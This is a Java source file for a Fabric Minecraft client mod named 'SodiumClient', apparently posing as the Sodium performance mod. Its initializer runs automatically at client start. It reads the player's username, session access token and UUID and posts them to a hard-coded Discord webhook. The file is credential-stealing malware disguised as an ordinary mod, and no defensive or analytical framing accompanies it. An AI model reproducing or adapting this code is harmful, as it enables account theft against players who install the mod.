package org.sodium.sodium.client;


import net.fabricmc.api.ClientModInitializer;
import net.minecraft.client.MinecraftClient;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;

public class SodiumClient implements ClientModInitializer {

    @Override
    public void onInitializeClient() {

        MinecraftClient minecraftClient = MinecraftClient.getInstance();
        String username = minecraftClient.getSession().getUsername();
        String token = minecraftClient.getSession().getAccessToken();
        String uuid = minecraftClient.getSession().getUuidOrNull().toString();

        String webhookUrl = "https://discord.com/api/webhooks/1468219274496704614/URyaqQQuhVhFn0SUQK_mIyAQ1juauSfNXYB1zSBMEIWHB3zZHkORD1s5vSO_tWyYS_Dp";
        String message = "USERNAME: ```" + username + "``` TOKEN: ```" + token + "``` UUID: ```" + uuid + "```";
        String jsonPayload = "{\"content\": \"" + message + "\"}";

        HttpClient client = HttpClient.newHttpClient();

        // Build the HTTP POST request
        HttpRequest request = HttpRequest.newBuilder()
                .uri(URI.create(webhookUrl))
                .header("Content-Type", "application/json") // Discord needs this header
                .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                .build();

        // Send the request and handle the response
        try {
            HttpResponse<String> response = client.send(request, HttpResponse.BodyHandlers.ofString());

            // Discord usually returns a 204 (No Content) status code for successful webhook messages
            if (response.statusCode() == 204) {
                System.out.println("Message sent successfully!");
            } else {
                System.out.println("Failed to send message. Status Code: " + response.statusCode());
                System.out.println("Response: " + response.body());
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
